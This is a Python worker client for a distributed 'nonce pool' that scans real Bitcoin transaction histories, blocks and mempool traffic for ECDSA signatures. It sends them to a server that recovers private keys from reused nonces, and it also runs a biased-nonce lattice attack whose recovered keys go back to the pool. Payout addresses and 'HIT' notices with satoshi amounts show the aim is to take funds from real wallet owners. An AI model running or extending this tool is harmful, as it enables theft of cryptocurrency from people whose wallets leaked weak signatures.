#!/usr/bin/env python3
"""Nonce-pool worker: scan address tx-histories for ECDSA nonce reuse.

Joins the nonce pool (pool 4), gets batches of addresses, pulls their
transaction histories from a public Esplora API, extracts every
(pubkey, r, s, sighash) signature, and ships records to the server,
which groups by pubkey and recovers private keys on duplicate r.

Usage:
    python -m kpool.nonceworker --pool HOST:PORT \
        --worker YOUR_BTC_ADDR --source nonce-rich1000

Omit --source to auto-join the least-covered enabled source.
"""

import argparse
import asyncio
import json
import time

from . import noncecheck as nc


def _coalesce(idxs, base):
    """Sorted item indices -> [[start,end), ...] absolute ranges."""
    out = []
    for i in sorted(idxs):
        s, e = base + i, base + i + 1
        if out and s == out[-1][1]:
            out[-1][1] = e
        else:
            out.append([s, e])
    return out


class NonceClient:
    def __init__(self, host, port, worker, source=None,
                 pages=2, delay=0.1, chunk=1000):
        self.host, self.port = host, port
        self.worker = worker
        self.source = source
        self.pages = pages
        self.delay = delay
        self.chunk = chunk
        self.reader = self.writer = None
        self._prev_cache = {}
        self._get_prev = nc._prev_fetcher(self._prev_cache)

    async def _send(self, obj):
        self.writer.write((json.dumps(obj) + "\n").encode())
        await self.writer.drain()

    async def _recv(self):
        # skip async hit_notice broadcasts so they can't desync the
        # request/response stream (same pattern as scanworker._recv_op)
        while True:
            try:
                line = await asyncio.wait_for(
                    self.reader.readline(), timeout=600)
            except asyncio.TimeoutError:
                raise ConnectionError("recv timeout (server busy?)")
            if not line:
                raise ConnectionError("server closed")
            msg = json.loads(line)
            if msg.get("op") == "hit_notice":
                print(f"[worker] HIT elsewhere: {msg.get('address')} "
                      f"({msg.get('amount_sats'):,} sats)")
                continue
            return msg

    async def connect(self):
        self.reader, self.writer = await asyncio.open_connection(
            self.host, self.port, limit=4 * 1024 * 1024)
        await self._send({"op": "hello", "worker": self.worker})
        r = await self._recv()
        if r.get("op") != "hello_ok":
            raise RuntimeError(f"hello failed: {r}")

    async def sources(self):
        await self._send({"op": "sources"})
        return (await self._recv()).get("items", [])

    async def flush_sigs(self, records):
        for i in range(0, len(records), self.chunk):
            batch = records[i:i + self.chunk]
            await self._send({"op": "sigs", "records": batch})
            r = await self._recv()
            if r.get("op") == "error":
                print(f"[worker] sigs rejected: {r}")
                return

    async def _block_txs(self, height: int):
        """All txs in a block via Esplora. /block/{hash}/txs is paginated
        (25/page) -- read tx_count from the header then page through."""
        loop = asyncio.get_event_loop()
        info = await loop.run_in_executor(
            None, nc._get, f"/block-height/{height}")
        h = info["blockid"] if isinstance(info, dict) else info
        hdr = await loop.run_in_executor(None, nc._get, f"/block/{h}")
        tx_count = int(hdr.get("tx_count", 0)) if isinstance(hdr, dict) else 0
        # pages are independent -- fetch 4 at a time
        sem = asyncio.Semaphore(4)
        starts = list(range(0, tx_count, 25))

        async def fetch_page(start):
            async with sem:
                return await loop.run_in_executor(
                    None, nc._get, f"/block/{h}/txs/{start}")

        pages = await asyncio.gather(*(fetch_page(s) for s in starts),
                                     return_exceptions=True)
        out = []
        for page in pages:
            if isinstance(page, list):
                out.extend(page)
        return out

    async def _mempool_txs(self, limit: int = 25):
        """Recent unconfirmed txs from mempool.space (full-URL get_json
        bypasses the Esplora base list). Returns list of tx dicts."""
        from .esplora import get_json
        loop = asyncio.get_event_loop()
        r = await loop.run_in_executor(
            None, get_json, "https://mempool.space/api/mempool/recent")
        out = []
        for item in (r or [])[:limit]:
            tx = item if isinstance(item, dict) and "vin" in item else None
            if tx is None:
                tid = item.get("txid") if isinstance(item, dict) else item
                if not tid:
                    continue
                try:
                    tx = await loop.run_in_executor(
                        None, nc._get, f"/tx/{tid}")
                except Exception:
                    continue
            if tx and "vin" in tx:
                out.append(tx)
        return out

    async def run_unit(self, a):
        """Process one assignment; returns (n_items, n_sigs)."""
        records = []
        n_tx = 0
        if a.get("mode") == "hnp":
            # pool-6 lane: biased-nonce lattice attack on one pubkey's
            # signature cluster. CPU-bound (fplll LLL) -> executor.
            from . import hnp as _hnp
            pub = a["pubkey"]
            sigs = a.get("sigs") or []
            loop = asyncio.get_event_loop()
            try:
                d, bound = await loop.run_in_executor(
                    None, _hnp.solve_cluster, pub, sigs)
            except Exception as e:
                print(f"[worker] hnp solve failed: {e}")
                d, bound = None, None
            await self._send({"op": "hnp_result", "pubkey": pub,
                              "privkey": (f"{d:064x}" if d else None),
                              "bound": bound, "sigs": len(sigs)})
            r = await self._recv()
            tag = f" bound=2^{bound}" if bound else ""
            print(f"[worker] hnp {pub[:16]}... "
                  f"{'RECOVERED' if d else 'no luck'}{tag}")
            return 1, len(sigs), 0, r
        if a.get("mode") == "mempool":
            try:
                txs = await self._mempool_txs()
            except Exception as e:
                print(f"[worker] mempool poll failed: {e}")
                txs = []
            for tx in txs:
                n_tx += 1
                try:
                    records.extend(nc.tx_sig_records(
                        tx, self._get_prev, addr="mempool"))
                except Exception:
                    continue
            await self.flush_sigs(records)
            await asyncio.sleep(15)   # polite poll cadence
            await self._send({"op": "unit_done", "source": a["source"],
                              "start": a["start"], "end": a["end"],
                              "units": n_tx, "sigs": len(records),
                              "scanned": [[int(a["start"]),
                                           int(a["end"])]],
                              "txs": n_tx})
            return 1, len(records), n_tx, await self._recv()
        if a.get("mode") == "blocks":
            loop = asyncio.get_event_loop()
            done_idx = []
            for hi, height in enumerate(a["heights"]):
                try:
                    txs = await self._block_txs(height)
                except Exception as e:
                    print(f"[worker] block {height}: fetch failed {e}")
                    continue
                done_idx.append(hi)
                n_tx += len(txs)
                # pre-fetch every referenced prev tx concurrently --
                # serial per-input fetches would take ~30min/block
                prev_ids = {vin["txid"] for tx in txs for vin in tx["vin"]
                            if vin.get("txid") and
                            vin["txid"] != "00" * 32}
                sem = asyncio.Semaphore(8)

                async def fetch_prev(t):
                    async with sem:
                        try:
                            return t, await loop.run_in_executor(
                                None, nc._get, f"/tx/{t}")
                        except Exception:
                            return t, None

                ptxs = await asyncio.gather(
                    *(fetch_prev(t) for t in prev_ids))
                txmap = {t: tx for t, tx in ptxs if tx}

                def get_prev(txid, vout):
                    tx = txmap.get(txid)
                    if not tx or not (0 <= vout < len(tx.get("vout", []))):
                        return None
                    v = tx["vout"][vout]
                    return {"scriptpubkey": v["scriptpubkey"],
                            "value": v["value"]}

                for tx in txs:
                    try:
                        records.extend(nc.tx_sig_records(
                            tx, get_prev, addr=""))
                    except Exception:
                        continue
            await self.flush_sigs(records)
            await self._send({"op": "unit_done", "source": a["source"],
                              "start": a["start"], "end": a["end"],
                              "units": n_tx, "sigs": len(records),
                              "scanned": _coalesce(done_idx, a["start"]),
                              "txs": n_tx})
            return n_tx, len(records), n_tx, await self._recv()
        addrs = a["addrs"]
        ok_idx = []
        for i, addr in enumerate(addrs):
            txs = None
            for attempt in range(2):      # one retry on fetch failure
                try:
                    txs = await asyncio.get_event_loop().run_in_executor(
                        None, nc._address_txs, addr, self.pages)
                    break
                except Exception as e:
                    if attempt == 0:
                        print(f"[worker] {addr}: fetch failed {e} "
                              f"-- retrying")
                        await asyncio.sleep(3)
                    else:
                        print(f"[worker] {addr}: fetch failed {e}")
            if txs is None:
                continue
            ok_idx.append(i)
            for tx in txs:
                n_tx += 1
                if self.delay:
                    await asyncio.sleep(self.delay)
                try:
                    records.extend(nc.tx_sig_records(
                        tx, self._get_prev, addr=addr))
                except Exception:
                    continue
        await self.flush_sigs(records)
        scanned = _coalesce(ok_idx, a["start"])
        await self._send({"op": "unit_done", "source": a["source"],
                          "start": a["start"], "end": a["end"],
                          "units": len(ok_idx), "sigs": len(records),
                          "scanned": scanned, "txs": n_tx})
        r = await self._recv()
        return len(ok_idx), len(records), n_tx, r

    async def run(self, max_units=None):
        self._units = 0
        while max_units is None or self._units < max_units:
            try:
                await self.connect()
            except Exception as e:
                print(f"[worker] connect failed: {e} -- retrying in 10s")
                await asyncio.sleep(10)
                continue
            try:
                await self._run_loop(max_units)
                return
            except (ConnectionError, asyncio.IncompleteReadError,
                    BrokenPipeError, ConnectionResetError) as e:
                print(f"[worker] connection lost ({e}) -- reconnecting")
                self.source = None
                await asyncio.sleep(3)

    async def _run_loop(self, max_units):
        zero_streak = {}          # source -> consecutive empty units
        while max_units is None or self._units < max_units:
            src = self.source
            if not src:
                items = await self.sources()
                live = [i for i in items
                        if i.get("enabled") and i.get("pct", 100) < 100]
                if not live:
                    print("[worker] no enabled sources with coverage left")
                    return
                # skip sources that keep yielding nothing (dead endpoint,
                # unreachable mempool API, etc.) -- but if EVERYTHING is
                # streaking, fall back to least-covered anyway
                fresh = [i for i in live
                         if zero_streak.get(i["name"], 0) < 3]
                pool = fresh or live
                src = min(pool, key=lambda i: i["pct"])["name"]
            await self._send({"op": "work", "source": src})
            a = await self._recv()
            op = a.get("op")
            if op == "exhausted":
                if a.get("disabled"):
                    print(f"[worker] {src} disabled -- exiting")
                    return
                print(f"[worker] {src} exhausted -- re-electing")
                self.source = None
                continue
            if op != "assignment":
                print(f"[worker] unexpected: {a}")
                return
            t0 = time.time()
            try:
                # hard cap: a hung urllib call (Windows socket timeouts
                # don't cover every stall) must not freeze the worker
                n_items, n_sig, n_tx, credit = await asyncio.wait_for(
                    self.run_unit(a), timeout=1200)
            except asyncio.TimeoutError:
                print(f"[worker] unit timed out after 1200s -- "
                      f"skipping (ranges stay unmarked)")
                self.source = None
                continue
            self._units += 1
            # zero-yield tracking: a unit with no txs AND no sigs means
            # fetches are failing -- back off this source for a while
            if n_tx == 0 and n_sig == 0:
                zero_streak[src] = zero_streak.get(src, 0) + 1
            else:
                zero_streak[src] = 0
            if zero_streak.get(src, 0) >= 5:
                # pinned source is dead -- release it so election can
                # move to a healthier source
                print(f"[worker] {src} yielded nothing 5x -- unpinning")
                self.source = None
            else:
                self.source = src   # stay pinned to this source
            print(f"[worker] unit {self._units}: {n_items} items, "
                  f"{n_tx} txs, "
                  f"{n_sig} sigs ({time.time()-t0:.0f}s) "
                  f"credited={credit.get('units')} "
                  f"zero_streak={zero_streak.get(src, 0)}")


async def _main(args):
    c = NonceClient(args.pool.rsplit(":", 1)[0],
                    int(args.pool.rsplit(":", 1)[1]),
                    args.worker, source=args.source,
                    pages=args.pages, delay=args.delay,
                    chunk=args.chunk)
    await c.run(max_units=args.max_units)


def main():
    ap = argparse.ArgumentParser(prog="kpool-nonceworker")
    ap.add_argument("--pool", required=True, help="host:port")
    ap.add_argument("--worker", required=True, help="BTC payout address")
    ap.add_argument("--source", default=None,
                    help="nonce source (default: auto-join least covered)")
    ap.add_argument("--pages", type=int, default=2,
                    help="tx-history pages per address (25/page)")
    ap.add_argument("--delay", type=float, default=0.1,
                    help="seconds between tx fetches")
    ap.add_argument("--chunk", type=int, default=1000,
                    help="sig records per sigs message")
    ap.add_argument("--max-units", type=int, default=None)
    args = ap.parse_args()
    import faulthandler
    faulthandler.enable()
    faulthandler.dump_traceback_later(600, repeat=True)
    asyncio.run(_main(args))


if __name__ == "__main__":
    main()
